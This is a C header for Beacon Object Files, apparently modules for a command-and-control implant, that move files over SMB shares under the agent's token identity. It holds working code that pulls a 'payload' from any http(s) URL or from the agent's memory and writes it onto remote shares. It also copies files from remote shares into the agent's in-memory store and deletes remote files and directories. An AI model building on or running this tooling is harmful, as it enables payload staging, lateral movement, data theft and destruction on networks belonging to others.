/*
 * cifs_bof.h — shared helpers for the cifs_upload / cifs_download / cifs_rm
 * BOFs.
 *
 * The BOF runs inside the agent process. Remote file I/O goes through
 * Kernel32's SMB redirector, so the agent's token or netlogon session decides
 * which identity the share sees. Source and destination staging use the
 * agent's HostReadFile/HostWriteFile bridge for memfs and Win32 file I/O for
 * disk paths. The objects are built for Windows amd64 and 386.
 */

#ifndef CIFS_BOF_H
#define CIFS_BOF_H

#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>
#include <windows.h>

#define CIFS_CALLBACK_OUTPUT 0x0
#define CIFS_CALLBACK_ERROR 0x0d

#define CIFS_GENERIC_READ 0x80000000u
#define CIFS_GENERIC_WRITE 0x40000000u
#define CIFS_FILE_SHARE_READ 0x00000001u
#define CIFS_FILE_SHARE_WRITE 0x00000002u
#define CIFS_CREATE_ALWAYS 2u
#define CIFS_OPEN_EXISTING 3u
#define CIFS_FILE_ATTRIBUTE_NORMAL 0x80u
#define CIFS_FILE_FLAG_BACKUP_SEMANTICS 0x02000000u
#define CIFS_ERROR_FILE_NOT_FOUND 2u
#define CIFS_ERROR_PATH_NOT_FOUND 3u
#define CIFS_ERROR_ACCESS_DENIED 5u
#define CIFS_ERROR_ALREADY_EXISTS 183u
#define CIFS_ERROR_DIR_NOT_EMPTY 145u

#define CIFS_MAX_FILE (256u * 1024u * 1024u)
#define CIFS_MAX_CHUNK (16u * 1024u * 1024u)
#define CIFS_DEFAULT_CHUNK (1024u * 1024u)

#ifndef _WINHTTP_H_
typedef void *HINTERNET;
#endif
#ifndef INTERNET_PORT
typedef WORD INTERNET_PORT;
#endif

__declspec(dllimport) void BeaconOutput(int type, const char *data, int len);

__declspec(dllimport) int HostReadFile(const char *path, unsigned char **out,
                                       unsigned long *len, char *err,
                                       int err_cap);
__declspec(dllimport) int HostWriteFile(const char *path,
                                        const unsigned char *data,
                                        unsigned long len, char *err,
                                        int err_cap);
__declspec(dllimport) void HostFree(void *ptr);

WINBASEAPI HANDLE WINAPI KERNEL32$CreateFileW(LPCWSTR, DWORD, DWORD,
                                              LPSECURITY_ATTRIBUTES, DWORD,
                                              DWORD, HANDLE);
WINBASEAPI WINBOOL WINAPI KERNEL32$WriteFile(HANDLE, LPCVOID, DWORD, LPDWORD,
                                             LPOVERLAPPED);
WINBASEAPI WINBOOL WINAPI KERNEL32$ReadFile(HANDLE, LPVOID, DWORD, LPDWORD,
                                            LPOVERLAPPED);
WINBASEAPI WINBOOL WINAPI KERNEL32$CloseHandle(HANDLE);
WINBASEAPI WINBOOL WINAPI KERNEL32$GetFileSizeEx(HANDLE, PLARGE_INTEGER);
WINBASEAPI DWORD WINAPI KERNEL32$GetLastError(void);
WINBASEAPI WINBOOL WINAPI KERNEL32$CreateDirectoryW(LPCWSTR,
                                                    LPSECURITY_ATTRIBUTES);
WINBASEAPI WINBOOL WINAPI KERNEL32$DeleteFileW(LPCWSTR);
WINBASEAPI WINBOOL WINAPI KERNEL32$RemoveDirectoryW(LPCWSTR);
WINBASEAPI DWORD WINAPI KERNEL32$SetFileAttributesW(LPCWSTR, DWORD);
WINBASEAPI int WINAPI KERNEL32$MultiByteToWideChar(UINT, DWORD, LPCCH, int,
                                                   LPWSTR, int);
WINBASEAPI int WINAPI KERNEL32$WideCharToMultiByte(UINT, DWORD, LPCWCH, int,
                                                   LPSTR, int, LPCCH, LPBOOL);

/* WinHTTP is resolved from winhttp.dll by the COFF loader's $ import split. */
WINBASEAPI HINTERNET WINAPI WINHTTP$WinHttpOpen(LPCWSTR, DWORD, LPCWSTR,
                                                LPCWSTR, DWORD);
WINBASEAPI HINTERNET WINAPI WINHTTP$WinHttpConnect(HINTERNET, LPCWSTR,
                                                   INTERNET_PORT, DWORD);
WINBASEAPI HINTERNET WINAPI WINHTTP$WinHttpOpenRequest(HINTERNET, LPCWSTR,
                                                       LPCWSTR, LPCWSTR,
                                                       LPCWSTR, LPCWSTR *,
                                                       DWORD);
WINBASEAPI WINBOOL WINAPI WINHTTP$WinHttpSendRequest(HINTERNET, LPCWSTR, DWORD,
                                                     LPVOID, DWORD, DWORD,
                                                     DWORD_PTR);
WINBASEAPI WINBOOL WINAPI WINHTTP$WinHttpReceiveResponse(HINTERNET, LPVOID);
WINBASEAPI WINBOOL WINAPI WINHTTP$WinHttpReadData(HINTERNET, LPVOID, DWORD,
                                                  LPDWORD);
WINBASEAPI WINBOOL WINAPI WINHTTP$WinHttpQueryHeaders(HINTERNET, DWORD, LPCWSTR,
                                                      LPVOID, LPDWORD, LPDWORD);
WINBASEAPI WINBOOL WINAPI WINHTTP$WinHttpSetTimeouts(HINTERNET, int, int, int,
                                                     int);
WINBASEAPI WINBOOL WINAPI WINHTTP$WinHttpCloseHandle(HINTERNET);

#define CIFS_WINHTTP_ACCESS_TYPE_NO_PROXY 1u
#define CIFS_WINHTTP_QUERY_STATUS_CODE 19u
#define CIFS_WINHTTP_QUERY_FLAG_NUMBER 0x20000000u
#define CIFS_WINHTTP_FLAG_SECURE 0x00800000u

typedef struct {
  char *buffer;
  int length;
  int size;
} cifs_datap;

static void cifs_data_parse(cifs_datap *p, char *buffer, int size) {
  if (p == NULL)
    return;
  p->buffer = NULL;
  p->length = 0;
  p->size = 0;
  if (buffer == NULL || size < 4)
    return;
  int body = 0;
  memcpy(&body, buffer, 4);
  int available = size - 4;
  if (body < 0 || body > available)
    body = available;
  p->buffer = buffer + 4;
  p->length = body;
  p->size = body;
}

static char *cifs_data_extract(cifs_datap *p, int *out_len) {
  if (out_len != NULL)
    *out_len = 0;
  if (p == NULL || p->buffer == NULL || p->length < 4)
    return NULL;
  int n = 0;
  memcpy(&n, p->buffer, 4);
  p->buffer += 4;
  p->length -= 4;
  if (n < 0 || n > p->length)
    return NULL;
  char *out = p->buffer;
  p->buffer += n;
  p->length -= n;
  if (out_len != NULL)
    *out_len = n;
  return out;
}

static int cifs_data_int(cifs_datap *p) {
  if (p == NULL || p->buffer == NULL || p->length < 4)
    return 0;
  int v = 0;
  memcpy(&v, p->buffer, 4);
  p->buffer += 4;
  p->length -= 4;
  return v;
}

static void cifs_output(int type, const void *data, size_t len) {
  if (data == NULL || len == 0)
    return;
  const char *p = (const char *)data;
  while (len > 0) {
    int n = len > 0x7fffffffu ? 0x7fffffff : (int)len;
    BeaconOutput(type, p, n);
    p += n;
    len -= (size_t)n;
  }
}

static void cifs_ok(const char *fmt, ...) {
  char buf[2048];
  va_list ap;
  va_start(ap, fmt);
  int n = vsnprintf(buf, sizeof(buf), fmt, ap);
  va_end(ap);
  if (n > 0)
    cifs_output(
        CIFS_CALLBACK_OUTPUT, buf,
        (size_t)((size_t)n < sizeof(buf) ? (size_t)n : sizeof(buf) - 1));
}

static void cifs_err(const char *fmt, ...) {
  char buf[2048];
  va_list ap;
  va_start(ap, fmt);
  int n = vsnprintf(buf, sizeof(buf), fmt, ap);
  va_end(ap);
  if (n > 0)
    cifs_output(
        CIFS_CALLBACK_ERROR, buf,
        (size_t)((size_t)n < sizeof(buf) ? (size_t)n : sizeof(buf) - 1));
}

static void cifs_usage(void) {
  cifs_ok(
      "[*] cifs_upload / cifs_download / cifs_rm work with remote SMB/CIFS "
      "shares\n"
      "    under the module's token/ticket identity (no agent on the target).\n"
      "  upload:   cifs_upload --src <memfs:///file|C:\\path|http(s)://url> "
      "--dest \\\\SERVER\\SHARE\\dir\\file [--chunk_kb 1024] [--delete_src "
      "true] "
      "[--verify true]\n"
      "  download: cifs_download --src \\\\SERVER\\SHARE\\dir\\file --dest "
      "<memfs:///file|C:\\path> [--chunk_kb 1024] [--verify true]\n"
      "  delete:   cifs_rm --dest \\\\SERVER\\SHARE\\dir\\file | --rmdir "
      "true\n");
}

static int cifs_is_memfs(const char *path) {
  return path != NULL && strncmp(path, "memfs://", 8) == 0;
}

static int cifs_is_url(const char *path) {
  if (path == NULL)
    return 0;
  return strncmp(path, "http://", 7) == 0 || strncmp(path, "https://", 8) == 0;
}

static int cifs_is_unc(const wchar_t *path) {
  return path != NULL && path[0] == L'\\' && path[1] == L'\\' &&
         path[2] != L'\0' && path[3] != L'\0';
}

static wchar_t *cifs_wide(const char *text) {
  if (text == NULL)
    return NULL;
  int n = KERNEL32$MultiByteToWideChar(65001, 0, text, -1, NULL, 0);
  if (n <= 0)
    return NULL;
  wchar_t *out = (wchar_t *)malloc((size_t)n * sizeof(wchar_t));
  if (out == NULL)
    return NULL;
  if (KERNEL32$MultiByteToWideChar(65001, 0, text, -1, out, n) <= 0) {
    free(out);
    return NULL;
  }
  return out;
}

static char *cifs_strip_quotes(char *text) {
  if (text == NULL)
    return text;
  while (*text == ' ' || *text == '\t')
    text++;
  size_t n = strlen(text);
  while (n > 0 && (text[n - 1] == ' ' || text[n - 1] == '\t' ||
                   text[n - 1] == '\r' || text[n - 1] == '\n'))
    text[--n] = '\0';
  if (n >= 2 && ((text[0] == '"' && text[n - 1] == '"') ||
                 (text[0] == '\'' && text[n - 1] == '\''))) {
    text[n - 1] = '\0';
    return text + 1;
  }
  return text;
}

/* Extract a NUL-terminated argument slice and reject length-prefixed blobs
 * whose declared length does not contain a terminator. */
static char *cifs_data_arg(cifs_datap *p) {
  int n = 0;
  char *s = cifs_data_extract(p, &n);
  if (s == NULL || n <= 0 || memchr(s, '\0', (size_t)n) == NULL)
    return NULL;
  return cifs_strip_quotes(s);
}

static int cifs_same_bytes(const unsigned char *a, const unsigned char *b,
                           size_t len) {
  return len == 0 || memcmp(a, b, len) == 0;
}

/* Read an upload source: URL, memfs, or a local disk path. */
static int cifs_read_source(const char *src, unsigned char **out,
                            size_t *out_len, char *err, int err_cap);
/* Keep the WinHTTP path out of the BOF entry frame: its locals and WinHTTP
 * calls must not bloat the loader's stack when the compiler inlines. */
static __attribute__((noinline)) int cifs_http_get(const char *url,
                                                   unsigned char **out,
                                                   size_t *out_len, char *err,
                                                   int err_cap);

static int cifs_read_disk(const char *path, unsigned char **out,
                          size_t *out_len) {
  *out = NULL;
  *out_len = 0;
  FILE *f = fopen(path, "rb");
  if (f == NULL) {
    return -1;
  }
  if (fseek(f, 0, SEEK_END) != 0) {
    fclose(f);
    return -1;
  }
  long n = ftell(f);
  if (n < 0 || (size_t)n > CIFS_MAX_FILE) {
    fclose(f);
    return -1;
  }
  rewind(f);
  unsigned char *buf = (unsigned char *)malloc(n > 0 ? (size_t)n : 1);
  if (buf == NULL) {
    fclose(f);
    return -1;
  }
  size_t got = n > 0 ? fread(buf, 1, (size_t)n, f) : 0;
  int failed = ferror(f) || got != (size_t)n;
  fclose(f);
  if (failed) {
    free(buf);
    return -1;
  }
  *out = buf;
  *out_len = got;
  return 0;
}

/* Buffers from HostReadFile belong to the agent heap and must be released
 * through HostFree; disk and HTTP sources use the BOF CRT heap. */
static void cifs_free_source(const char *src, unsigned char *data) {
  if (data == NULL)
    return;
  if (src != NULL && cifs_is_memfs(src))
    HostFree(data);
  else
    free(data);
}

static int cifs_read_source(const char *src, unsigned char **out,
                            size_t *out_len, char *err, int err_cap) {
  *out = NULL;
  *out_len = 0;
  if (src == NULL || src[0] == '\0') {
    snprintf(err, (size_t)err_cap, "source is empty");
    return -1;
  }
  if (cifs_is_url(src)) {
    return cifs_http_get(src, out, out_len, err, err_cap);
  }
  if (cifs_is_memfs(src)) {
    unsigned long n = 0;
    unsigned char *data = NULL;
    int st = HostReadFile(src, &data, &n, err, err_cap);
    if (st != 0 || data == NULL) {
      if (data != NULL)
        HostFree(data);
      if (err[0] == '\0')
        snprintf(err, (size_t)err_cap,
                 "memfs read failed; memfs staging requires a C agent");
      return -1;
    }
    if ((size_t)n > CIFS_MAX_FILE) {
      HostFree(data);
      snprintf(err, (size_t)err_cap, "source is too large");
      return -1;
    }
    *out = data;
    *out_len = (size_t)n;
    return 0;
  }
  if (cifs_read_disk(src, out, out_len) != 0) {
    snprintf(err, (size_t)err_cap,
             "cannot read source '%s' on this agent (stage it in memfs or use "
             "http(s)://)",
             src);
    return -1;
  }
  return 0;
}

static int cifs_write_dest(const char *dest, const unsigned char *data,
                           size_t len, char *err, int err_cap) {
  if (cifs_is_memfs(dest)) {
    int st = HostWriteFile(dest, data, (unsigned long)len, err, err_cap);
    if (st != 0) {
      if (err[0] == '\0')
        snprintf(err, (size_t)err_cap,
                 "memfs write failed; memfs staging requires a C agent");
      return -1;
    }
    return 0;
  }
  if (dest == NULL || strncmp(dest, "\\\\", 2) == 0) {
    snprintf(err, (size_t)err_cap,
             "dest must be a memfs:/// path or a local path");
    return -1;
  }
  wchar_t *wdest = cifs_wide(dest);
  if (wdest == NULL) {
    snprintf(err, (size_t)err_cap, "invalid destination path");
    return -1;
  }
  HANDLE h = KERNEL32$CreateFileW(wdest, CIFS_GENERIC_WRITE, 0, NULL,
                                  CIFS_CREATE_ALWAYS,
                                  CIFS_FILE_ATTRIBUTE_NORMAL, NULL);
  if (h == INVALID_HANDLE_VALUE) {
    snprintf(err, (size_t)err_cap, "CreateFileW(dest) failed: %lu",
             (unsigned long)KERNEL32$GetLastError());
    free(wdest);
    return -1;
  }
  size_t off = 0;
  while (off < len) {
    DWORD want = (DWORD)(len - off > 0x100000u ? 0x100000u : len - off);
    DWORD wrote = 0;
    if (!KERNEL32$WriteFile(h, data + off, want, &wrote, NULL) || wrote == 0) {
      snprintf(err, (size_t)err_cap, "WriteFile(dest) failed: %lu",
               (unsigned long)KERNEL32$GetLastError());
      KERNEL32$CloseHandle(h);
      free(wdest);
      return -1;
    }
    off += wrote;
  }
  KERNEL32$CloseHandle(h);
  free(wdest);
  return 0;
}

/* Parse a UNC path and create its directory chain, excluding the file name.
 * The full path stays in one wide string so CreateFileW sees the same
 * server/share spelling the operator supplied. */
static int cifs_ensure_remote_dirs(wchar_t *path, wchar_t **out_file) {
  if (out_file != NULL)
    *out_file = NULL;
  if (!cifs_is_unc(path))
    return -1;
  wchar_t *last = wcsrchr(path, L'\\');
  if (last == NULL || last[1] == L'\0')
    return -1;
  wchar_t saved = last[1];
  last[1] = L'\0';
  wchar_t *cur = (wchar_t *)malloc((wcslen(path) + 1) * sizeof(wchar_t));
  if (cur == NULL) {
    last[1] = saved;
    return -1;
  }
  wcscpy(cur, path);
  last[1] = saved;
  if (out_file != NULL)
    *out_file = last + 1;

  /* \\\\server\\share → create subdirectories one component at a time. */
  size_t len = wcslen(cur);
  if (len < 3) {
    free(cur);
    return -1;
  }
  size_t server = 2;
  size_t sep = server;
  while (cur[sep] != L'\\' && cur[sep] != L'\0')
    sep++;
  if (cur[sep] != L'\\') {
    free(cur);
    return -1;
  }
  size_t start = sep + 1;
  sep = start;
  while (cur[sep] != L'\\' && cur[sep] != L'\0')
    sep++;
  if (cur[sep] != L'\\') {
    free(cur);
    return 0; /* file directly under the share */
  }
  while (cur[sep] == L'\\') {
    size_t end = sep + 1;
    while (cur[end] != L'\\' && cur[end] != L'\0')
      end++;
    if (cur[end] == L'\0')
      break;
    wchar_t saved_sep = cur[end];
    cur[end] = L'\0';
    if (!KERNEL32$CreateDirectoryW(cur, NULL)) {
      DWORD e = KERNEL32$GetLastError();
      if (e != CIFS_ERROR_ALREADY_EXISTS) {
        cifs_err("CreateDirectoryW %ls: %lu\n", cur, (unsigned long)e);
        free(cur);
        return -1;
      }
    }
    cur[end] = saved_sep;
    sep = end;
  }
  free(cur);
  return 0;
}

static HANDLE cifs_open_remote(const wchar_t *path, DWORD access,
                               DWORD creation) {
  return KERNEL32$CreateFileW(path, access,
                              CIFS_FILE_SHARE_READ | CIFS_FILE_SHARE_WRITE,
                              NULL, creation, CIFS_FILE_ATTRIBUTE_NORMAL, NULL);
}

static int cifs_remote_size(HANDLE h, uint64_t *size) {
  LARGE_INTEGER li;
  *size = 0;
  if (!KERNEL32$GetFileSizeEx(h, &li) || li.QuadPart < 0)
    return -1;
  *size = (uint64_t)li.QuadPart;
  return 0;
}

static int cifs_read_remote(HANDLE h, unsigned char *buf, size_t total,
                            size_t chunk) {
  size_t got = 0;
  while (got < total) {
    DWORD want = (DWORD)(total - got > chunk ? chunk : total - got);
    DWORD n = 0;
    if (!KERNEL32$ReadFile(h, buf + got, want, &n, NULL) || n == 0)
      return -1;
    got += n;
  }
  return 0;
}

static int cifs_write_remote(HANDLE h, const unsigned char *buf, size_t total,
                             size_t chunk) {
  size_t off = 0;
  while (off < total) {
    DWORD want = (DWORD)(total - off > chunk ? chunk : total - off);
    DWORD n = 0;
    if (!KERNEL32$WriteFile(h, buf + off, want, &n, NULL) || n == 0)
      return -1;
    off += n;
  }
  return 0;
}

/* ---- built-in HTTP GET --------------------------------------------------- */

static int cifs_http_append(unsigned char **buf, size_t *len, size_t *cap,
                            const unsigned char *data, size_t n) {
  if (*len + n > CIFS_MAX_FILE)
    return -1;
  if (*len + n > *cap) {
    size_t next = *cap ? *cap : 8192;
    while (next < *len + n) {
      if (next > CIFS_MAX_FILE / 2)
        next = CIFS_MAX_FILE;
      else
        next *= 2;
    }
    unsigned char *p = (unsigned char *)realloc(*buf, next);
    if (p == NULL)
      return -1;
    *buf = p;
    *cap = next;
  }
  memcpy(*buf + *len, data, n);
  *len += n;
  return 0;
}

static __attribute__((noinline)) int cifs_http_get(const char *url,
                                                   unsigned char **out,
                                                   size_t *out_len, char *err,
                                                   int err_cap) {
  *out = NULL;
  *out_len = 0;
  int secure = 0;
  const char *p = NULL;
  if (strncmp(url, "http://", 7) == 0)
    p = url + 7;
  else if (strncmp(url, "https://", 8) == 0) {
    secure = 1;
    p = url + 8;
  } else {
    snprintf(err, (size_t)err_cap, "not an http(s) URL");
    return -1;
  }
  const char *slash = strchr(p, '/');
  const char *host_end = slash != NULL ? slash : p + strlen(p);
  const char *colon = NULL;
  for (const char *q = p; q < host_end; q++) {
    if (*q == ':') {
      colon = q;
      break;
    }
  }
  size_t host_len =
      colon != NULL ? (size_t)(colon - p) : (size_t)(host_end - p);
  if (host_len == 0 || host_len > 1024) {
    snprintf(err, (size_t)err_cap, "invalid URL host");
    return -1;
  }
  char host[1025];
  memcpy(host, p, host_len);
  host[host_len] = '\0';
  INTERNET_PORT port = secure ? 443 : 80;
  if (colon != NULL) {
    const char *ps = colon + 1;
    size_t plen = strlen(ps);
    long parsed = 0;
    if (plen == 0 || plen > 5) {
      snprintf(err, (size_t)err_cap, "invalid URL port");
      return -1;
    }
    for (size_t i = 0; i < plen; i++) {
      if (ps[i] < '0' || ps[i] > '9') {
        snprintf(err, (size_t)err_cap, "invalid URL port");
        return -1;
      }
      parsed = parsed * 10 + (ps[i] - '0');
    }
    if (parsed < 1 || parsed > 65535) {
      snprintf(err, (size_t)err_cap, "invalid URL port");
      return -1;
    }
    port = (INTERNET_PORT)parsed;
  }
  const char *path = slash != NULL ? slash : "/";

  wchar_t *whost = cifs_wide(host);
  wchar_t *wpath = cifs_wide(path);
  if (whost == NULL || wpath == NULL) {
    snprintf(err, (size_t)err_cap, "cannot encode URL");
    free(whost);
    free(wpath);
    return -1;
  }

  HINTERNET session = WINHTTP$WinHttpOpen(
      NULL, CIFS_WINHTTP_ACCESS_TYPE_NO_PROXY, NULL, NULL, 0);
  HINTERNET connect = NULL;
  HINTERNET request = NULL;
  int rc = -1;
  unsigned char *buf = NULL;
  size_t len = 0, cap = 0;
  if (session == NULL) {
    snprintf(err, (size_t)err_cap, "WinHttpOpen failed: %lu",
             (unsigned long)KERNEL32$GetLastError());
    goto done;
  }
  WINHTTP$WinHttpSetTimeouts(session, 10000, 10000, 10000, 30000);
  connect = WINHTTP$WinHttpConnect(session, whost, port, 0);
  if (connect == NULL) {
    snprintf(err, (size_t)err_cap, "WinHttpConnect failed: %lu",
             (unsigned long)KERNEL32$GetLastError());
    goto done;
  }
  request = WINHTTP$WinHttpOpenRequest(connect, L"GET", wpath, NULL, NULL, NULL,
                                       secure ? CIFS_WINHTTP_FLAG_SECURE : 0);
  if (request == NULL) {
    snprintf(err, (size_t)err_cap, "WinHttpOpenRequest failed: %lu",
             (unsigned long)KERNEL32$GetLastError());
    goto done;
  }
  if (!WINHTTP$WinHttpSendRequest(request, NULL, 0, NULL, 0, 0, 0) ||
      !WINHTTP$WinHttpReceiveResponse(request, NULL)) {
    snprintf(err, (size_t)err_cap, "HTTP request failed: %lu",
             (unsigned long)KERNEL32$GetLastError());
    goto done;
  }
  DWORD status = 0, status_len = sizeof(status);
  if (!WINHTTP$WinHttpQueryHeaders(request,
                                   CIFS_WINHTTP_QUERY_STATUS_CODE |
                                       CIFS_WINHTTP_QUERY_FLAG_NUMBER,
                                   NULL, &status, &status_len, NULL) ||
      status != 200) {
    snprintf(err, (size_t)err_cap, "HTTP status %lu", (unsigned long)status);
    goto done;
  }
  unsigned char chunk[8192];
  for (;;) {
    DWORD got = 0;
    if (!WINHTTP$WinHttpReadData(request, chunk, sizeof(chunk), &got)) {
      snprintf(err, (size_t)err_cap, "WinHttpReadData failed: %lu",
               (unsigned long)KERNEL32$GetLastError());
      goto done;
    }
    if (got == 0)
      break;
    if (cifs_http_append(&buf, &len, &cap, chunk, got) != 0) {
      snprintf(err, (size_t)err_cap, "HTTP body is too large");
      goto done;
    }
  }
  *out = buf;
  *out_len = len;
  buf = NULL;
  rc = 0;

done:
  free(buf);
  if (request != NULL)
    WINHTTP$WinHttpCloseHandle(request);
  if (connect != NULL)
    WINHTTP$WinHttpCloseHandle(connect);
  if (session != NULL)
    WINHTTP$WinHttpCloseHandle(session);
  free(whost);
  free(wpath);
  return rc;
}

/* ---- commands ------------------------------------------------------------ */

static int cifs_upload_cmd(char *src, char *dest, int chunk_kb, int delete_src,
                           int verify) {
  if (src == NULL || dest == NULL || src[0] == '\0' || dest[0] == '\0') {
    cifs_usage();
    cifs_err("Fail: both src and dest are required\n");
    return -1;
  }
  if (chunk_kb <= 0)
    chunk_kb = 1024;
  size_t chunk = (size_t)chunk_kb * 1024;
  if (chunk == 0 || chunk > CIFS_MAX_CHUNK)
    chunk = CIFS_DEFAULT_CHUNK;

  wchar_t *wdest = cifs_wide(dest);
  if (!cifs_is_unc(wdest)) {
    cifs_usage();
    cifs_err("Fail: dest must be a full UNC path under an existing share\n");
    free(wdest);
    return -1;
  }
  wchar_t *remote_file = NULL;
  if (cifs_ensure_remote_dirs(wdest, &remote_file) != 0) {
    cifs_err("Fail: cannot prepare destination directories\n");
    free(wdest);
    return -1;
  }
  /* cifs_ensure_remote_dirs returns a pointer into wdest. */
  if (remote_file == NULL || remote_file[0] == '\0') {
    cifs_err("Fail: dest has no file name\n");
    free(wdest);
    return -1;
  }

  unsigned char *data = NULL;
  size_t len = 0;
  char err[256] = {0};
  cifs_ok("[*] cifs_upload: %s  ->  %s\n", src, dest);
  if (cifs_read_source(src, &data, &len, err, (int)sizeof(err)) != 0) {
    cifs_err("Fail: %s\n", err[0] ? err : "cannot read source");
    free(wdest);
    return -1;
  }
  cifs_ok("[*] Payload size: %llu bytes\n", (unsigned long long)len);

  HANDLE h = cifs_open_remote(wdest, CIFS_GENERIC_WRITE, CIFS_CREATE_ALWAYS);
  if (h == INVALID_HANDLE_VALUE) {
    cifs_err("Fail: CreateFileW %s: %lu\n", dest,
             (unsigned long)KERNEL32$GetLastError());
    cifs_free_source(src, data);
    free(wdest);
    return -1;
  }
  int rc = 0;
  if (cifs_write_remote(h, data, len, chunk) != 0) {
    cifs_err("Fail: WriteFile at remote path (upload interrupted)\n");
    rc = -1;
  }
  KERNEL32$CloseHandle(h);

  if (rc == 0 && verify) {
    HANDLE vh = cifs_open_remote(wdest, CIFS_GENERIC_READ, CIFS_OPEN_EXISTING);
    uint64_t actual = 0;
    if (vh == INVALID_HANDLE_VALUE || cifs_remote_size(vh, &actual) != 0 ||
        actual != (uint64_t)len) {
      cifs_err("Fail: upload verify failed (remote size mismatch)\n");
      rc = -1;
    } else {
      cifs_ok("[+] Verified: %llu bytes on %s\n", (unsigned long long)len,
              dest);
    }
    if (vh != INVALID_HANDLE_VALUE)
      KERNEL32$CloseHandle(vh);
  }

  if (rc == 0 && delete_src && !cifs_is_url(src)) {
    if (cifs_is_memfs(src)) {
      cifs_err("[!] memfs delete is not exposed to BOFs; source left in "
               "memfs\n");
    } else {
      wchar_t *wsrc = cifs_wide(src);
      if (wsrc == NULL || !KERNEL32$DeleteFileW(wsrc))
        cifs_err("[!] cannot remove source %s\n", src);
      else
        cifs_ok("[*] Removed source %s\n", src);
      free(wsrc);
    }
  }

  if (rc == 0)
    cifs_ok("[+] Upload complete: %llu bytes -> %s\n", (unsigned long long)len,
            dest);
  cifs_free_source(src, data);
  free(wdest);
  return rc;
}

static int cifs_download_cmd(char *src, char *dest, int chunk_kb, int verify) {
  if (src == NULL || dest == NULL || src[0] == '\0' || dest[0] == '\0') {
    cifs_usage();
    cifs_err("Fail: both src and dest are required\n");
    return -1;
  }
  if (dest[0] == '\\' && dest[1] == '\\') {
    cifs_usage();
    cifs_err("Fail: dest must be a memfs:/// path or a local path (not a "
             "UNC share)\n");
    return -1;
  }
  if (chunk_kb <= 0)
    chunk_kb = 1024;
  size_t chunk = (size_t)chunk_kb * 1024;
  if (chunk == 0 || chunk > CIFS_MAX_CHUNK)
    chunk = CIFS_DEFAULT_CHUNK;

  wchar_t *wsrc = cifs_wide(src);
  if (!cifs_is_unc(wsrc)) {
    cifs_usage();
    cifs_err("Fail: src must be a full UNC path under an existing share\n");
    free(wsrc);
    return -1;
  }
  cifs_ok("[*] cifs_download: %s  ->  %s\n", src, dest);
  HANDLE h = cifs_open_remote(wsrc, CIFS_GENERIC_READ, CIFS_OPEN_EXISTING);
  if (h == INVALID_HANDLE_VALUE) {
    cifs_err("Fail: CreateFileW %s: %lu\n", src,
             (unsigned long)KERNEL32$GetLastError());
    free(wsrc);
    return -1;
  }
  uint64_t size = 0;
  if (cifs_remote_size(h, &size) != 0 || size == 0 ||
      size > (uint64_t)CIFS_MAX_FILE) {
    cifs_err("Fail: %s is empty or too large\n", src);
    KERNEL32$CloseHandle(h);
    free(wsrc);
    return -1;
  }
  cifs_ok("[*] Remote file size: %llu bytes\n", (unsigned long long)size);
  unsigned char *data = (unsigned char *)malloc((size_t)size);
  if (data == NULL || cifs_read_remote(h, data, (size_t)size, chunk) != 0) {
    cifs_err("Fail: ReadFile at remote path (download interrupted)\n");
    free(data);
    KERNEL32$CloseHandle(h);
    free(wsrc);
    return -1;
  }
  KERNEL32$CloseHandle(h);

  char err[256] = {0};
  if (cifs_write_dest(dest, data, (size_t)size, err, (int)sizeof(err)) != 0) {
    cifs_err("Fail: %s\n", err[0] ? err : "cannot write destination");
    free(data);
    free(wsrc);
    return -1;
  }

  int rc = 0;
  if (verify) {
    HANDLE vh = cifs_open_remote(wsrc, CIFS_GENERIC_READ, CIFS_OPEN_EXISTING);
    uint64_t again = 0;
    if (vh == INVALID_HANDLE_VALUE || cifs_remote_size(vh, &again) != 0 ||
        again != size) {
      cifs_err("Fail: download verify failed (remote size changed)\n");
      rc = -1;
    } else {
      unsigned char *second = (unsigned char *)malloc((size_t)size);
      if (second == NULL ||
          cifs_read_remote(vh, second, (size_t)size, chunk) != 0 ||
          !cifs_same_bytes(data, second, (size_t)size)) {
        cifs_err("Fail: re-read of %s does not match the first download\n",
                 src);
        rc = -1;
      } else {
        cifs_ok("[+] Verified: re-read of %s matches (%llu bytes)\n", src,
                (unsigned long long)size);
      }
      free(second);
    }
    if (vh != INVALID_HANDLE_VALUE)
      KERNEL32$CloseHandle(vh);
  }
  if (rc == 0)
    cifs_ok("[+] Download complete: %llu bytes -> %s\n",
            (unsigned long long)size, dest);
  free(data);
  free(wsrc);
  return rc;
}

static int cifs_delete_cmd(char *dest, int rmdir) {
  if (dest == NULL || dest[0] == '\0') {
    cifs_usage();
    cifs_err("Fail: dest (UNC path to the file or directory to remove) is "
             "required\n");
    return -1;
  }
  wchar_t *wdest = cifs_wide(dest);
  if (!cifs_is_unc(wdest)) {
    cifs_usage();
    cifs_err("Fail: dest must be a full UNC path under an existing share\n");
    free(wdest);
    return -1;
  }
  cifs_ok("[*] cifs_rm: removing %s %s\n", rmdir ? "directory" : "file", dest);
  WINBOOL ok;
  if (rmdir)
    ok = KERNEL32$RemoveDirectoryW(wdest);
  else {
    KERNEL32$SetFileAttributesW(wdest, CIFS_FILE_ATTRIBUTE_NORMAL);
    ok = KERNEL32$DeleteFileW(wdest);
  }
  if (!ok) {
    DWORD e = KERNEL32$GetLastError();
    cifs_err("Fail: %s %s: error %lu\n", rmdir ? "directory" : "file", dest,
             (unsigned long)e);
    free(wdest);
    return -1;
  }
  HANDLE h = KERNEL32$CreateFileW(
      wdest, 0, CIFS_FILE_SHARE_READ | CIFS_FILE_SHARE_WRITE, NULL,
      CIFS_OPEN_EXISTING,
      rmdir ? CIFS_FILE_FLAG_BACKUP_SEMANTICS : CIFS_FILE_ATTRIBUTE_NORMAL,
      NULL);
  if (h != INVALID_HANDLE_VALUE) {
    KERNEL32$CloseHandle(h);
    cifs_err("Fail: destination is still accessible after removal\n");
    free(wdest);
    return -1;
  }
  DWORD confirm_err = KERNEL32$GetLastError();
  if (confirm_err != CIFS_ERROR_FILE_NOT_FOUND &&
      confirm_err != CIFS_ERROR_PATH_NOT_FOUND)
    cifs_err("[!] cannot re-open to confirm removal (error %lu)\n",
             (unsigned long)confirm_err);
  cifs_ok("[+] Removed %s %s\n", rmdir ? "directory" : "file", dest);
  free(wdest);
  return 0;
}

#endif /* CIFS_BOF_H */
